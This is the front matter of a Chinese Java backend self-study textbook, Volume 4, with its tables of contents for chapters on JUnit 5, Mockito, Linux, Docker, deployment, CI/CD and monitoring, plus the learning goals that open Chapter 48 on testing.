**JAVA BACKEND DEVELOPMENT**

# Java 后端开发完整自学教材

### 从 0 到 1 · 系统 · 深入 · 就业导向

## 第四卷　VOLUME 4

# 测试、Linux、Docker 与部署

### _Testing, Linux, Docker & Deployment_

**本卷内容：**JUnit 5 · Mockito · Spring Boot Test · Linux · Docker 与 Compose · 部署与

Nginx · CI/CD · 监控与可观测性

**Client · Browser / App**

**Controller · Spring MVC**

**Service · Business Logic**

**Mapper · MyBatis**

**MySQL · Redis · RabbitMQ**

JDK 21 · Spring Boot 3.5 · MySQL 8.4 · Redis 7.4 · RabbitMQ 4.1 · Docker 2026 版

# Java 后端开发完整自学教材 · 第四卷 目录

# [目录](#java-后端开发完整自学教材--第四卷-目录)

| [**全书总目录（全五卷结构）**](#java-后端开发完整自学教材--第四卷-全书总目录) | [**5**](#java-后端开发完整自学教材--第四卷-全书总目录) |
| --- | ---: |
| [**PHASE 7 · 测试（Testing）**](#phase-7) | [**8**](#phase-7) |
| [**第 48 章　测试基础与 JUnit 5**](#java-后端开发完整自学教材--第四卷-第-48-章-测试基础与-junit-5) | [**9**](#java-后端开发完整自学教材--第四卷-第-48-章-测试基础与-junit-5) |
| [48.1 为什么要写测试](#481-为什么要写测试-must-know) | [10](#481-为什么要写测试-must-know) |
| [48.2 测试类型：单元、集成与端到端](#482-测试类型单元集成与端到端-must-know) | [11](#482-测试类型单元集成与端到端-must-know) |
| [48.3 好测试的特征：FIRST 原则](#4823-测试金字塔) | [12](#4823-测试金字塔) |
| [48.4 JUnit 5 架构与依赖](#484-junit-5-架构与依赖-must-know) | [13](#484-junit-5-架构与依赖-must-know) |
| [48.5 第一个测试与断言](#485-第一个测试与断言-must-know) | [17](#485-第一个测试与断言-must-know) |
| [48.6 生命周期：@BeforeEach、@AfterEach、@BeforeAll、@AfterAll](#4861-四个生命周期注解) | [22](#4861-四个生命周期注解) |
| [48.7 测试结构与命名：AAA 与 Given-When-Then](#487-测试结构与命名aaa-与-given-when-then-must-know) | [25](#487-测试结构与命名aaa-与-given-when-then-must-know) |
| [48.8 组织测试：@DisplayName、@Nested、@Disabled、@Tag、@RepeatedTest](#单的状态是待支付已支付的订单可以发货已支付的订单不能取消错误码-order_status_invalid状态保持不变已发货的订单确认收货后变为已完成某天其中一-条变红不用打开代码就知道哪条业务规则被破坏了) | [27](#单的状态是待支付已支付的订单可以发货已支付的订单不能取消错误码-order_status_invalid状态保持不变已发货的订单确认收货后变为已完成某天其中一-条变红不用打开代码就知道哪条业务规则被破坏了) |
| [48.9 参数化测试](#4884-tag给测试分类) | [29](#4884-tag给测试分类) |
| [48.10 AssertJ 流式断言](#常见错误-同时写了-test-和-parameterizedtest) | [34](#常见错误-同时写了-test-和-parameterizedtest) |
| [48.11 测试什么：设计测试用例](#4811-测试什么设计测试用例-must-know) | [37](#4811-测试什么设计测试用例-must-know) |
| [48.12 运行测试：IDEA 与 Maven](#4812-运行测试idea-与-maven-must-know) | [39](#4812-运行测试idea-与-maven-must-know) |
| [48.13 测试覆盖率：JaCoCo](#根本原因root-causesurefire-只把名字匹配规则的类交给-junit-platformjupiter-引擎只认领) | [42](#根本原因root-causesurefire-只把名字匹配规则的类交给-junit-platformjupiter-引擎只认领) |
| [48.14 TDD 简介：红 → 绿 → 重构](#4814-tdd-简介红--绿--重构-should-know) | [47](#4814-tdd-简介红--绿--重构-should-know) |
| [48.15 测试保护重构：先写测试，再重构](#4815-测试保护重构先写测试再重构-must-know) | [49](#4815-测试保护重构先写测试再重构-must-know) |
| [48.16 后端实战：PriceCalculator、OrderStatus、自定义校验器与时间](#4816-后端实战pricecalculatororderstatus自定义校验器与时-间-must-know) | [53](#4816-后端实战pricecalculatororderstatus自定义校验器与时-间-must-know) |

[本章练习 58](#4817-本章练习) · [迷你项目 61](#练习-48-16下面的参数化测试一运行就报错一个用例都没有执行根据报错修复它并说明有几种改-法) · [面试题 64](#扩展挑战) · [本章小结 68](#4820-本章小结) · [掌握检查清单 69](#4821-掌握检查清单mastery-checklist) · [练习答案与解析 69](#4821-掌握检查清单mastery-checklist)

| [**第 49 章　Mockito 与 Spring Boot 测试**](#java-后端开发完整自学教材--第四卷-第-49-章-mockito-与-spring-boot-测试) | [**74**](#java-后端开发完整自学教材--第四卷-第-49-章-mockito-与-spring-boot-测试) |
| --- | ---: |
| [49.1 为什么需要 Mock](#491-为什么需要-mock-must-know) | [75](#491-为什么需要-mock-must-know) |
| [49.2 测试替身：Dummy、Stub、Fake、Mock、Spy](#492-测试替身dummystubfakemockspy-should-know) | [77](#492-测试替身dummystubfakemockspy-should-know) |
| [49.3 Mockito 基础](#493-mockito-基础-must-know) | [78](#493-mockito-基础-must-know) |
| [49.4 Mockito 注解](#494-mockito-注解-must-know) | [84](#494-mockito-注解-must-know) |
| [49.5 ArgumentCaptor：验证传给依赖的参数](#4943-captor) | [87](#4943-captor) |
| [49.6 void 方法、BDDMockito 与严格桩](#496-void-方法bddmockito-与严格桩-should-know) | [88](#496-void-方法bddmockito-与严格桩-should-know) |
| [49.7 该 mock 什么、不该 mock 什么](#497-该-mock-什么不该-mock-什么-must-know) | [91](#497-该-mock-什么不该-mock-什么-must-know) |
| [49.8 Service 层单元测试完整示例：OrderService.createOrder](#开发者思维-验证状态还是验证交互) | [94](#开发者思维-验证状态还是验证交互) |
| [49.9 Spring Boot 测试切片](#499-spring-boot-测试切片-must-know) | [99](#499-spring-boot-测试切片-must-know) |
| [49.10 MockMvc 与 @MockitoBean](#4910-mockmvc-与-mockitobean-must-know) | [102](#4910-mockmvc-与-mockitobean-must-know) |
| [49.11 测试校验与异常处理](#另外切片测试默认在断言失败时自动打印同样的内容-autoconfiguremockmvc-的-print-默认输出到控制-台-printonlyonfailure-默认为-true-所以-anddoprint-只在调试时临时加上即可常驻在测试中-会让日志很吵) | [106](#另外切片测试默认在断言失败时自动打印同样的内容-autoconfiguremockmvc-的-print-默认输出到控制-台-printonlyonfailure-默认为-true-所以-anddoprint-只在调试时临时加上即可常驻在测试中-会让日志很吵) |
| [49.12 测试安全](#用切片测试逐项检查错误映射常常能发现处理器的遗漏例如本章工程最初的-globalexceptionhandler-没-有处理路径参数类型不匹配-get-apiordersabc-抛出的-methodargumenttypemismatchexception-被兜底处-理器变成了-500这本该是客户端错误练习-49-10-会带你用测试发现并修复它) | [108](#用切片测试逐项检查错误映射常常能发现处理器的遗漏例如本章工程最初的-globalexceptionhandler-没-有处理路径参数类型不匹配-get-apiordersabc-抛出的-methodargumenttypemismatchexception-被兜底处-理器变成了-500这本该是客户端错误练习-49-10-会带你用测试发现并修复它) |
| [49.13 集成测试与数据库：H2 与 Testcontainers](#4913-集成测试与数据库h2-与-testcontainers-should-know) | [115](#4913-集成测试与数据库h2-与-testcontainers-should-know) |
| [49.14 测试数据管理](#4914-测试数据管理-should-know) | [119](#4914-测试数据管理-should-know) |
| [49.15 测试金字塔在 Spring Boot 项目中的落地](#最佳实践-让测试数据有据可查) | [122](#最佳实践-让测试数据有据可查) |
| [本章练习 124](#4916-本章练习) · [迷你项目 127](#练习-49-15为了少写几个类某同学的切片测试只写了-importsecurityconfigclass-并且-mockitobean-了-orderservice-和-jwtservice-报错如下请修复并说明怎样从这类报错快速判断该用-import-还是-mockitobean-) · [面试题 129](#测试中没有-mock-实体dto-clock-和被测类本身没有依赖下标的字段错误断言没有不带类型的-never-重载验证) · [本章小结 133](#4919-本章小结) · [掌握检查清单 134](#4920-掌握检查清单mastery-checklist) · [练习答案与解析](#4920-掌握检查清单mastery-checklist) | [ 134](#4920-掌握检查清单mastery-checklist) |
| [**Phase 7 阶段验收：测试（Testing）**](#java-后端开发完整自学教材--第四卷-phase-7-阶段验收测试testing) | [**140**](#java-后端开发完整自学教材--第四卷-phase-7-阶段验收测试testing) |
| [**PHASE 8 · 运维与部署（DevOps & Deployment）**](#phase-8) | [**148**](#phase-8) |
| [**第 50 章　Linux 基础与服务器操作**](#java-后端开发完整自学教材--第四卷-第-50-章-linux-基础与服务器操作) | [**149**](#java-后端开发完整自学教材--第四卷-第-50-章-linux-基础与服务器操作) |
| [50.1 为什么后端必须会 Linux；常见发行版](#5012-发行版同一个内核不同的整机方案-must-know) | [150](#5012-发行版同一个内核不同的整机方案-must-know) |
| [50.2 获得 Linux 环境](#502-获得-linux-环境-must-know) | [151](#502-获得-linux-环境-must-know) |

| Java 后端开发完整自学教材 · 第四卷 | 目录 |
| --- | ---: |
| [50.3 Shell 与终端](#503-shell-与终端-must-know) | [154](#503-shell-与终端-must-know) |
| [50.4 文件系统层次](#504-文件系统层次-must-know) | [155](#504-文件系统层次-must-know) |
| [50.5 文件与目录](#505-文件与目录-must-know) | [156](#505-文件与目录-must-know) |
| [50.6 查看文件](#5054-ln--s符号链接-should-know) | [158](#5054-ln--s符号链接-should-know) |
| [50.7 搜索与文本处理](#507-搜索与文本处理-must-know) | [160](#507-搜索与文本处理-must-know) |
| [50.8 编辑器：vim 生存指南与 nano](#508-编辑器vim-生存指南与-nano-must-know) | [166](#508-编辑器vim-生存指南与-nano-must-know) |
| [50.9 用户与权限](#509-用户与权限-must-know) | [167](#509-用户与权限-must-know) |
| [50.10 进程](#5010-进程-must-know) | [171](#5010-进程-must-know) |
| [50.11 端口与网络](#5011-端口与网络-must-know) | [175](#5011-端口与网络-must-know) |
| [50.12 服务管理：systemd](#5012-服务管理systemd-must-know) | [179](#5012-服务管理systemd-must-know) |
| [50.13 软件安装：apt / dnf 与 JDK 21](#5013-软件安装apt--dnf-与-jdk-21-must-know) | [184](#5013-软件安装apt--dnf-与-jdk-21-must-know) |
| [50.14 远程操作：ssh 密钥、scp 与 rsync](#5014-远程操作ssh-密钥scp-与-rsync-must-know) | [185](#5014-远程操作ssh-密钥scp-与-rsync-must-know) |
| [50.15 磁盘、内存与压缩](#可能原因possible-causes1-本机私钥权限太宽ssh-拒绝使用它2-服务器上-ssh-或) | [189](#可能原因possible-causes1-本机私钥权限太宽ssh-拒绝使用它2-服务器上-ssh-或) |
| [50.16 环境变量、Shell 脚本与 cron](#5016-环境变量shell-脚本与-cron-should-know) | [191](#5016-环境变量shell-脚本与-cron-should-know) |
| [50.17 实战训练：部署 MiniMall 并排查启动失败](#复杂逻辑都放进脚本第三一定要把输出重定向到日志文件---21-否则任务失败了你不会知-道执行记录可以用-grep-cron-varlogsyslog-或-journalctl--u-cron-查看systemd-的-timer-单元-是-cron-的现代替代品日志直接进-journal第-52-章介绍证书自动续期时会用到它) | [197](#复杂逻辑都放进脚本第三一定要把输出重定向到日志文件---21-否则任务失败了你不会知-道执行记录可以用-grep-cron-varlogsyslog-或-journalctl--u-cron-查看systemd-的-timer-单元-是-cron-的现代替代品日志直接进-journal第-52-章介绍证书自动续期时会用到它) |
| [本章练习 208](#5018-本章练习) · [迷你项目 211](#5019-迷你项目在-wsl2-或-linux-虚拟机上手动部署-minimall) · [面试题 212](#5020-面试题) · [本章小结 215](#5021-本章小结) · [掌握检查清单 216](#5022-掌握检查清单mastery-checklist) · | [练习答案与解析 217](#5023-练习答案与解析) |
| [**第 51 章　Docker 与 Docker Compose**](#java-后端开发完整自学教材--第四卷-第-51-章-docker-与-docker-compose) | [**222**](#java-后端开发完整自学教材--第四卷-第-51-章-docker-与-docker-compose) |
| [51.1 为什么需要 Docker](#511-为什么需要-docker-must-know) | [223](#511-为什么需要-docker-must-know) |
| [51.2 容器与虚拟机；Docker 架构](#512-容器与虚拟机docker-架构-must-know) | [224](#512-容器与虚拟机docker-架构-must-know) |
| [51.3 安装 Docker](#513-安装-docker-must-know) | [227](#513-安装-docker-must-know) |
| [51.4 镜像 Image](#5134-国内镜像加速) | [229](#5134-国内镜像加速) |
| [51.5 容器 Container](#更新工具如第-53-章的-dependabot定期提交升级) | [232](#更新工具如第-53-章的-dependabot定期提交升级) |
| [51.6 端口映射与“容器里的 localhost”](#516-端口映射与容器里的-localhost-must-know) | [236](#516-端口映射与容器里的-localhost-must-know) |
| [51.7 数据卷 Volume](#517-数据卷-volume-must-know) | [238](#517-数据卷-volume-must-know) |
| 51.8 网络 Network | 240 |
| [51.9 Dockerfile 基础](#kubernetes-的-service-中会再次看到同一个思想调用方只认一个稳定的名字名字背后的实例可以随-时替换) | [242](#kubernetes-的-service-中会再次看到同一个思想调用方只认一个稳定的名字名字背后的实例可以随-时替换) |
| [51.10 Spring Boot Dockerfile 逐行解释](#5110-spring-boot-dockerfile-逐行解释-must-know) | [245](#5110-spring-boot-dockerfile-逐行解释-must-know) |
| [51.11 构建、打标签与推送镜像](#5111-构建打标签与推送镜像-must-know) | [251](#5111-构建打标签与推送镜像-must-know) |
| [51.12 Docker Compose](#5112-docker-compose-must-know) | [252](#5112-docker-compose-must-know) |
| [51.13 完整环境：Spring Boot + MySQL + Redis + RabbitMQ](#51125-常用命令) | [257](#51125-常用命令) |
| [51.14 常用排查方法与容器退出码](#docker-compose-logs-mysql-中能看到初始化脚本被执行示例输出节选省略了每行开头的服务名前缀和-时间) | [264](#docker-compose-logs-mysql-中能看到初始化脚本被执行示例输出节选省略了每行开头的服务名前缀和-时间) |
| [51.15 Docker 最佳实践](#可能原因possible-causes1-镜像的-cpu-架构与服务器不一致2-入口脚本使用了-windows-换行符或者文件损坏报错文字会不同) | [268](#可能原因possible-causes1-镜像的-cpu-架构与服务器不一致2-入口脚本使用了-windows-换行符或者文件损坏报错文字会不同) |
| [51.16 Kubernetes 简介](#5116-kubernetes-简介-advanced) | [269](#5116-kubernetes-简介-advanced) |
| [本章练习 271](#5117-本章练习) · [迷你项目 274](#5118-迷你项目用-docker-compose-一键运行完整-minimall-环境) · [面试题 275](#5119-面试题) · [本章小结 279](#5120-本章小结) · [掌握检查清单 280](#5121-掌握检查清单mastery-checklist) · | [练习答案与解析 280](#5121-掌握检查清单mastery-checklist) |
| [**第 52 章　部署上线：从 JAR 到生产环境**](#第-52-章) | [**285**](#第-52-章) |
| [52.1 部署全景：一个 jar 怎样变成线上服务](#521-部署全景一个-jar-怎样变成线上服务-must-know) | [286](#521-部署全景一个-jar-怎样变成线上服务-must-know) |
| [52.2 环境划分：dev / test / staging / prod](#522-环境划分dev--test--staging--prod-must-know) | [288](#522-环境划分dev--test--staging--prod-must-know) |
| [52.3 生产配置：同一个 jar，不同的环境](#522-环境划分dev--test--staging--prod-must-know) | [288](#522-环境划分dev--test--staging--prod-must-know) |
| [52.4 数据库配置与 Flyway 迁移](#5234-生产配置检查清单) | [293](#5234-生产配置检查清单) |
| [52.5 JVM 与启动参数](#525-jvm-与启动参数-must-know) | [301](#525-jvm-与启动参数-must-know) |
| [52.6 进程管理演进：前台 → nohup → systemd → Docker](#526-进程管理演进前台--nohup--systemd--docker-must-know) | [305](#526-进程管理演进前台--nohup--systemd--docker-must-know) |
| [52.7 日志：去哪里找、怎样不撑爆磁盘](#5264-docker连运行环境一起打包) | [308](#5264-docker连运行环境一起打包) |
| [52.8 反向代理：应用前面为什么还要站一个 Nginx](#528-反向代理应用前面为什么还要站一个-nginx-must-know) | [310](#528-反向代理应用前面为什么还要站一个-nginx-must-know) |
| [52.9 Nginx 基础](#529-nginx-基础-must-know) | [311](#529-nginx-基础-must-know) |
| [52.10 域名与 HTTPS](#远不要跳过-nginx--t-也不要在高峰期用-restart) | [322](#远不要跳过-nginx--t-也不要在高峰期用-restart) |
| [52.11 云服务器部署实操](#5211-云服务器部署实操-must-know) | [324](#5211-云服务器部署实操-must-know) |
| [52.12 部署方式对比与发布策略](#5212-部署方式对比与发布策略-should-know) | [327](#5212-部署方式对比与发布策略-should-know) |
| [52.13 优雅停机与健康检查](#5213-优雅停机与健康检查-should-know) | [331](#5213-优雅停机与健康检查-should-know) |
| [52.14 上线检查清单（Production Checklist）](#5214-上线检查清单production-checklist-must-know) | [333](#5214-上线检查清单production-checklist-must-know) |

| Java 后端开发完整自学教材 · 第四卷 |  |  |  | 目录 |
| --- | ---: | --- | --- | ---: |
| [52.15 备份与恢复](#5215-备份与恢复-should-know) |  |  |  | [334](#5215-备份与恢复-should-know) |
| [本章练习 337](#5216-本章练习) · [迷你项目 339](#5217-迷你项目把-minimall-部署到-linux) · [面试题 341](#扩展挑战-2) · [本章小结](#5219-本章小结) | [ 344](#5219-本章小结) | · | [掌握检查清单 345](#5220-掌握检查清单mastery-checklist) · [练习答案与解析](#5221-练习答案与解析) | [ 346](#5221-练习答案与解析) |
| [**第 53 章　CI/CD 与 GitHub Actions**](#java-后端开发完整自学教材--第四卷-第-53-章-cicd-与-github-actions) |  |  |  | [**351**](#java-后端开发完整自学教材--第四卷-第-53-章-cicd-与-github-actions) |
| [53.1 CI 与 CD：它们解决什么问题](#531-ci-与-cd它们解决什么问题-must-know) |  |  |  | [352](#531-ci-与-cd它们解决什么问题-must-know) |
| [53.2 流水线的阶段：Build → Test → Package → Scan → Deploy](#5314-什么时候不需要全套-cicd-should-know) |  |  |  | [354](#5314-什么时候不需要全套-cicd-should-know) |
| [53.3 GitHub Actions 核心概念](#5322-失败即停止为什么阶段是串联的-must-know) |  |  |  | [355](#5322-失败即停止为什么阶段是串联的-must-know) |
| [53.4 第一个 Workflow：提交即测试](#没有-pipefail-时管道的退出码取最后一个命令-tee-成功失败被吞掉了步骤显示为绿色) |  |  |  | [359](#没有-pipefail-时管道的退出码取最后一个命令-tee-成功失败被吞掉了步骤显示为绿色) |
| [53.5 逐行读懂 Workflow YAML](#5344-推送之后在-github-上查看结果-must-know) |  |  |  | [361](#5344-推送之后在-github-上查看结果-must-know) |
| [53.6 在 CI 中运行依赖服务的测试](#536-在-ci-中运行依赖服务的测试-should-know) |  |  |  | [367](#536-在-ci-中运行依赖服务的测试-should-know) |
| [53.7 构建并推送 Docker 镜像到 GHCR](#预防prevention代码中不出现-zoneidsystemdefault-与无参的-localdatetimenow-当) |  |  |  | [374](#预防prevention代码中不出现-zoneidsystemdefault-与无参的-localdatetimenow-当) |
| [53.8 通过 SSH 自动部署与 Secrets 管理](#538-通过-ssh-自动部署与-secrets-管理-should-know) |  |  |  | [378](#538-通过-ssh-自动部署与-secrets-管理-should-know) |
| 53.9 分支保护与 PR 检查 |  |  |  | 385 |
| [53.10 质量门禁：覆盖率、静态检查与依赖扫描](#5393-必需检查的名字从哪里来-must-know) |  |  |  | [387](#5393-必需检查的名字从哪里来-must-know) |
| [53.11 环境与手动审批](#5311-环境与手动审批-advanced) |  |  |  | [393](#5311-环境与手动审批-advanced) |
| [53.12 其他 CI 工具：Jenkins 与 GitLab CI](#53113-从持续交付走向持续部署-advanced) |  |  |  | [394](#53113-从持续交付走向持续部署-advanced) |
| [本章练习 396](#53123-对比与选择-should-know) · [迷你项目 400](#五实践任务-5) · [面试题 402](#5315-面试题) · [本章小结](#5316-本章小结) | [ 405](#5316-本章小结) | · | [掌握检查清单 405](#5316-本章小结) · [练习答案与解析](#5318-练习答案与解析) | [ 406](#5318-练习答案与解析) |
| [**第 54 章　监控与可观测性：Actuator、Metrics 与日志**](#第-54-章) |  |  |  | [**411**](#第-54-章) |
| [54.1 上线之后：你怎么知道系统是否正常](#541-上线之后你怎么知道系统是否正常-must-know) |  |  |  | [412](#541-上线之后你怎么知道系统是否正常-must-know) |
| [54.2 健康检查：存活与就绪](#5414-三者如何配合) |  |  |  | [413](#5414-三者如何配合) |
| [54.3 Spring Boot Actuator：端点、暴露与安全](#在-kubernetes-中运行时spring-boot-通过环境变量-kubernetes_service_host-等识别spring-boot) |  |  |  | [416](#在-kubernetes-中运行时spring-boot-通过环境变量-kubernetes_service_host-等识别spring-boot) |
| [54.4 health 详解：指示器、状态与健康组](#544-health-详解指示器状态与健康组-must-know) |  |  |  | [422](#544-health-详解指示器状态与健康组-must-know) |
| [54.5 Metrics 与 Micrometer：给业务装上仪表](#545-metrics-与-micrometer给业务装上仪表-must-know) |  |  |  | [427](#545-metrics-与-micrometer给业务装上仪表-must-know) |
| [54.6 Prometheus 与 Grafana](#546-prometheus-与-grafana-should-know) |  |  |  | [435](#546-prometheus-与-grafana-should-know) |
| [54.7 关键指标：上线后该盯着什么](#547-关键指标上线后该盯着什么-must-know) |  |  |  | [440](#547-关键指标上线后该盯着什么-must-know) |
| [54.8 日志聚合与 traceId](#5474-连接池指标hikaricpconnections) |  |  |  | [442](#5474-连接池指标hikaricpconnections) |
| [54.9 分布式追踪简介](#5482-elk-与-loki) |  |  |  | [443](#5482-elk-与-loki) |
| [54.10 告警与 SLO](#5410-告警与-slo-should-know) |  |  |  | [445](#5410-告警与-slo-should-know) |
| [54.11 运行时调整：/actuator/loggers](#54103-告警分级与告警疲劳) |  |  |  | [447](#54103-告警分级与告警疲劳) |
| [54.12 线上问题排查流程](#5412-线上问题排查流程-must-know) |  |  |  | [449](#5412-线上问题排查流程-must-know) |
| [本章练习 452](#5413-本章练习) · [迷你项目 455](#5414-迷你项目为-minimall-增加健康检查业务指标与-grafana-看-板) · [面试题 456](#扩展挑战-4) · [本章小结](#5416-本章小结) | [ 459](#5416-本章小结) | · | [掌握检查清单 460](#5417-掌握检查清单mastery-checklist) · [练习答案与解析](#5417-掌握检查清单mastery-checklist) | [ 460](#5417-掌握检查清单mastery-checklist) |
| [**Phase 8 阶段验收：运维与部署（DevOps & Deployment）**](#java-后端开发完整自学教材--第四卷-phase-8-阶段验收运维与部署devops--deployment) |  |  |  | [**467**](#java-后端开发完整自学教材--第四卷-phase-8-阶段验收运维与部署devops--deployment) |

# Java 后端开发完整自学教材 · 第四卷 全书总目录

# 全书总目录

整套教材共五卷、11 个阶段、67 章，为便于阅读分为 10 册 PDF。下面是全部分册的章节结构；本册详细目录（含页 码）见前文“目录”。章节编号全书连续。

### 第一卷（上）　后端全景与 Java 入门（Backend Overview & Java Fundamentals）

**Phase 1 · 入门基础（Beginner Foundation）** 第 1 章　后端开发全景：一次点击背后发生了什么

第 2 章　客户端-服务器架构与网络基础

第 3 章　开发环境与计算机基础：命令行、编码与第一个 Java 程序 第 4 章　Java 基础语法（一）：变量、数据类型、运算符与输入输出

第 5 章　Java 基础语法（二）：流程控制、方法与数组

第 6 章　字符串与常用类：String、StringBuilder、包装类与 BigDecimal

Phase 1 阶段验收

### 第一卷（中）　面向对象与 Java 核心（OOP & Java Core）

**Phase 2 · Java 核心（Java Core）** 第 7 章　面向对象（一）：类与对象、构造器、封装、访问修饰符、static 与 final

第 8 章　面向对象（二）：继承、多态、抽象类、接口、枚举与 record

第 9 章　集合框架：List、Set、Map 与 HashMap 原理 第 10 章　泛型

第 11 章　异常处理 第 12 章　Lambda、函数式接口与 Stream API

### 第一卷（下）　JVM、并发与工程工具（JVM, Concurrency & Engineering Tools）

**Phase 2 · Java 核心（Java Core）** 第 13 章　Optional 与日期时间 API

第 14 章　文件 I/O、注解与反射：读懂框架的基础 第 15 章　JVM 与内存基础

第 16 章　Java 并发编程基础 第 17 章　Git 版本控制与团队协作

第 18 章　Maven 项目构建与依赖管理 Phase 2 阶段验收

### 第二卷（上）　数据库与 Web 基础（Database & Web Fundamentals）

**Phase 3 · 数据库与 Web 基础（Database & Web Fundamentals）** 第 19 章　数据库基础与数据库设计

第 20 章　SQL 基础与 MySQL 实战（单表操作） 第 21 章　多表查询、子查询与高级 SQL

第 22 章　MySQL 索引原理与优化 第 23 章　事务、隔离级别与锁

第 24 章　MySQL 性能优化基础 第 25 章　JDBC：Java 与数据库通信的底层机制

第 26 章　HTTP 协议与 Web 基础 第 27 章　RESTful API 设计

Java 后端开发完整自学教材 · 第四卷 全书总目录

Phase 3 阶段验收

### 第二卷（下）　Spring 后端开发（Spring Backend Development）

**Phase 4 · Spring 后端开发（Spring Backend Development）** 第 28 章　Spring 核心：IoC 容器与依赖注入 第 29 章　Spring AOP 与代理机制

第 30 章　Spring Boot 入门与核心机制 第 31 章　Spring MVC：构建 REST API

第 32 章　后端分层架构：Controller、Service、Mapper 与 DTO

第 33 章　MyBatis 入门：Spring Boot 整合与 CRUD 第 34 章　参数校验 Validation

第 35 章　统一异常处理 第 36 章　日志 Logging

第 37 章　API 文档与接口测试：Swagger/OpenAPI 与 Postman

Phase 4 阶段验收

### 第三卷（上）　数据访问进阶与安全（Advanced Data Access & Security）

**Phase 5 · 安全与数据访问（Security & Data Access）**

第 38 章　MyBatis 进阶：动态 SQL、关联映射、分页与批处理 第 39 章　Spring 事务管理：@Transactional 原理与实践

第 40 章　Spring Security 基础：认证、授权与过滤器链

第 41 章　JWT 认证实战：注册、登录、Refresh Token 与登出

第 42 章　RBAC 权限控制：角色、权限、资源归属与方法级安全

第 43 章　Web 安全：OWASP 与后端安全实践 Phase 5 阶段验收

### 第三卷（下）　中间件：Redis 与 RabbitMQ（Middleware: Redis & RabbitMQ）

**Phase 6 · 中间件（Middleware）** 第 44 章　Redis 基础：数据结构与核心原理 第 45 章　Redis 实战：缓存设计、缓存问题与分布式锁 第 46 章　RabbitMQ 基础：消息队列模型与交换机

第 47 章　RabbitMQ 实战：可靠投递、重试、死信与幂等消费

Phase 6 阶段验收

### 第四卷　测试、Linux、Docker 与部署（Testing, Linux, Docker & Deployment）

**Phase 7 · 测试（Testing）** 第 48 章　测试基础与 JUnit 5

第 49 章　Mockito 与 Spring Boot 测试 Phase 7 阶段验收

**Phase 8 · 运维与部署（DevOps & Deployment）** 第 50 章　Linux 基础与服务器操作

第 51 章　Docker 与 Docker Compose 第 52 章　部署上线：从 JAR 到生产环境

第 53 章　CI/CD 与 GitHub Actions 第 54 章　监控与可观测性：Actuator、Metrics 与日志 Phase 8 阶段验收

Java 后端开发完整自学教材 · 第四卷 全书总目录

### 第五卷（上）　进阶后端（Advanced Backend）

**Phase 9 · 进阶后端（Advanced Backend）** 第 55 章　代码质量：Clean Code、SOLID 与重构 第 56 章　后端常用设计模式

第 57 章　后端进阶实战：异步、定时任务、事件、外部 API 与幂等设计 第 58 章　Spring Cloud 与微服务

第 59 章　性能优化：定位与解决慢接口 第 60 章　系统设计基础

第 61 章　后端调试与故障排查手册 Phase 9 阶段验收

### 第五卷（下）　综合项目与求职（Capstone Project & Job Readiness）

**Phase 10 · 综合项目（Complete Project）**

第 62 章　综合项目（一）：需求分析、数据库设计与 API 设计

第 63 章　综合项目（二）：项目骨架、CRUD 与核心业务

第 64 章　综合项目（三）：安全、缓存与消息队列

第 65 章　综合项目（四）：测试、容器化、部署与优化

Phase 10 阶段验收 **Phase 11 · 求职与面试（Job & Interview Preparation）**

第 66 章　求职准备：简历、作品集与项目讲解 第 67 章　面试准备：高频问题、场景题与模拟面试 Phase 11 阶段验收

附录 A　全书知识地图：后端开发者的心智模型 附录 B　术语表（Glossary）

附录 C　最终能力验收清单（Final Learning Checklist）

附录 D　版本速查与 Spring Boot 4 升级指南

Java 后端开发完整自学教材 · 第四卷 Phase 7 · 测试

# PHASE 7

# Phase 7　测试

### _Testing_

建立测试思维：用 JUnit 5、Mockito 与 Spring Boot Test 编写单元测试、切片测试和集成测试，让代码可

以放心重构。

| **第 48 章** | 测试基础与 JUnit 5 |
| --- | --- |
| **第 49 章** | Mockito 与 Spring Boot 测试 |
| **验收** | Phase 7 阶段验收（Mastery Checkpoint） |

## Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**PHASE 7 · TESTING · 测试**

**第 48 章**

# 测试基础与 JUnit 5

_Chapter 48 · Testing Fundamentals & JUnit 5_

**本章学习目标**

- 解释自动化测试的四个价值，区分单元测试、集成测试、端到端测试各自测什么、代价多大，并画出 测试金字塔。
- 用 FIRST 原则评审一个测试，指出它为什么慢、为什么会和别的测试互相影响、为什么时好时坏。
- 说明 JUnit 5 中 Platform、Jupiter、Vintage 的分工，为 Spring Boot 项目和纯 Maven 项目正确 配置测试依赖与 surefire。
- 编写使用常用断言、异常断言（同时检查消息）、生命周期方法、 `@Nested` 分组和参数化测试的测 试类，并用 AssertJ 写出可读的断言。
- 运用等价类划分、边界值分析、异常路径和状态转换设计测试用例，正确断言 `BigDecimal` 金额。
- 在 IDEA 和命令行中运行、筛选、调试测试，读懂 surefire 报告与 JaCoCo 覆盖率报告，配置覆盖 率门禁，并说出不该盲目追求 100% 的理由。
- 用 TDD 的“红—绿—重构”节奏实现一个小功能，用特征测试保护一次真实的重构。
- 独立排查“测试没有运行”“测试互相影响”“与时间有关的不稳定测试”“金额断言失败”等问 题。

**知识连接** **本章在路线图中的位置**

- **前置知识**：第 5 章“计算与输出分离”的方法设计；第 6 章 `BigDecimal` 的 `equals` 与 `compareTo` ；第 7 章 `Product` 的封装；第 8 章 `OrderStatus` 与 `canTransitionTo` ；第 11 章 `BusinessException` 与 `ErrorCode` ；第 13 章 `Clock` ；第 14 章注解、反射与迷你测试框架 `@MyTest` ；第 18 章 Maven 生命周期与 surefire；第 34 章自定义约束 `@Phone` 。
- **本章解决的问题**：怎样写一组能自动运行、能自己判断对错的代码，证明业务逻辑现在是对的，并且

在以后的每一次修改之后仍然是对的。

- **后续应用**：第 49 章用 Mockito 隔离依赖，并用 `@WebMvcTest` 、 `@MybatisTest` 测试 Controller 与

Mapper；第 53 章在 GitHub Actions 中运行测试，把覆盖率作为质量门禁；第 55 章在测试的保护 下重构代码；第 65 章为 LearnHub 补齐测试。

本章的代码与输出都来自真实运行：主线示例在同一个 Maven 工程中全部通过（配套源码 配套源码/章节示 例`/ch48-junit5/` ，共 174 个测试），调试训练中故意写错的代码则在这个工程的副本中复现。工程以 Spring Boot 3.5.16 为父 POM，只是借用它统一管理依赖版本；测试本身不启动 Spring 容器，那是第 49 章的内容。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 48.1 为什么要写测试 MUST KNOW

### 48.1.1 没有测试的代价：一次“顺手的优化”

